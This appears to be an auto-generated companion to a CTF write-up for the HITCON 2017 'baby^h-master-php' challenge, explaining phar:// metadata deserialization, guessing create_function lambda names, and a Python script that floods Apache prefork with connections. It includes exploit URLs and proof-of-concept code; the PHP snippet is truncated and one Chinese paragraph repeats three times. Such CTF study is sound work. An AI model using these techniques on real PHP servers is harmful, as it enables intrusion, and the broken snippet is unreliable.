# hitcon-2017-baby^h-master-php

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9522CAAA0DD61815`
> Repository: shimmeris/CTF-Web-Challenges
> Original path: Unserialization/hitcon-2017-baby^h-master-php/writeup/README.md
> Source: https://github.com/shimmeris/CTF-Web-Challenges/blob/ba741a2d18bd624b420e3b69874eed337578f91f/Unserialization/hitcon-2017-baby^h-master-php/writeup/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `deserialization`
**Platform:** CTF Web Challenges
**Difficulty:** 

## Description

简单的说，当使用 phar:// 协议读取 phar 文件的时候，文件内容会被解析成 phar 对象，然后 phar 对象内的 Metadata 信息会被反序列化。 在 upload 函数中调用了 file_get_content() 函数,可以利用 phar:// 协议读取本地 phar 文件(phar协议不支持远程文件) 因此只需在 VPS 生成一个 phar 文件, metadata 设置为 Admin 对象，就能调用 destruct 函数，然后利用 upload 访问 ?m=upload&url=http://ip 写到服务器 p牛的 PoC：

## Concept

简单的说，当使用 phar:// 协议读取 phar 文件的时候，文件内容会被解析成 phar 对象，然后 phar 对象内的 Metadata 信息会被反序列化。 在 upload 函数中调用了 file_get_content() 函数,可以利用 phar:// 协议读取本地 phar 文件(phar协议不支持远程文件) 因此只需在 VPS 生成一个 phar 文件, metadata 设置为 Admin 对象，就能调用 destruct 函数，然后利用 upload 访问 ?m=upload&url=http://ip 写到服务器 p牛的 PoC：

## Objective

Reproduce the documented solution for hitcon-2017-baby^h-master-php and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- phar 反序列化
- creat_function
- Apache-prefork

## Tools

python, file

## Phases

### analysis: phar 反序列化

简单的说，当使用 phar:// 协议读取 phar 文件的时候，文件内容会被解析成 phar 对象，然后 phar 对象内的 Metadata 信息会被反序列化。 在 upload 函数中调用了 file_get_content() 函数,可以利用 phar:// 协议读取本地 phar 文件(phar协议不支持远程文件) 因此只需在 VPS 生成一个 phar 文件, metadata 设置为 Admin 对象，就能调用 destruct 函数，然后利用 upload 访问 ?m=upload&url=http://ip 写到服务器 p牛的 PoC：

```php
';
$p->setMetadata(new Admin());
$p->setStub('GIF89a');
rename(__DIR__ . '/avatar.phar', __DIR__ . '/avatar.gif');
?>
```

### analysis: creat_function

在 payload 下载后，我们便需要访问它，但是获取 flag 的方式有两种 一是使用 my_function_$random 函数，但是 $random 是随机数，不可能猜出来；二便是直接调用 $FLAG 函数 但 $FLAG 函数是通过 create_function 创建，并没有设置函数名字，但其实这里声明的函数是有函数名的，匿名函数会被设置为\x00lambda_%d，%d 是从 1 递增的，直到最大长度结束。 但是我们并不知道当前的匿名函数到底有多少个, 因为每访问一次题目就会生成一个匿名函数。

```php
$FLAG = create_function("", 'die(`/read_flag`);');
```

### analysis: Apache-prefork

来自 Pr0phet 师傅的 wp: Apache-prefork 模型(默认模型)在接受请求后会如何处理,首先Apache会默认生成5个child server去等待用户连接, 默认最高可生成256 个 child server, 这时候如果用户大量请求, Apache就会在处理完 MaxRequestsPerChild 个tcp连接后kill掉这个进程,开启一个新进程处理请求(这里猜测Orange大大应该修改了默认的0,因为0为永不kill掉子进程 这样就无法fork出新进程了) 在这个新进程里面匿名函数就会是从1开始的了 这里我们可以通过大量的请求来迫使 Pre-fork 模式启动的 Apache 启动新的线程，这样 %d 会刷新为1，就可以预测了。 运行 Orange 师傅给的 PoC 同时尝试访问 ?m=upload&url=phar:///var/www/data/xxx&lucky=%00lambda_1（xxx为 orange+ip 的 md5） 拿到 Flag

```python
import requests
import socket
import time
from multiprocessing.dummy import Pool as ThreadPool
try:
    requests.packages.urllib3.disable_warnings()
except:
    pass

def run(i):
    while 1:
        HOST = '127.0.0.1'
        PORT = 8007
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.connect((HOST, PORT))
        s.sendall('GET / HTTP/1.1\nHost: 127.0.0.1:8007\nConnection: Keep-Alive\n\n')
        # s.close()
        print 'ok'
        time.sleep(0.5)

i = 8
pool = ThreadPool( i )
result = pool.map_async( run, range(i) ).get(0xffff)
```

## Source

- Repository: `shimmeris/CTF-Web-Challenges`
- Path: `Unserialization/hitcon-2017-baby^h-master-php/writeup/README.md`
- Commit: `ba741a2d18bd624b420e3b69874eed337578f91f`
- URL: https://github.com/shimmeris/CTF-Web-Challenges/blob/ba741a2d18bd624b420e3b69874eed337578f91f/Unserialization/hitcon-2017-baby^h-master-php/writeup/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
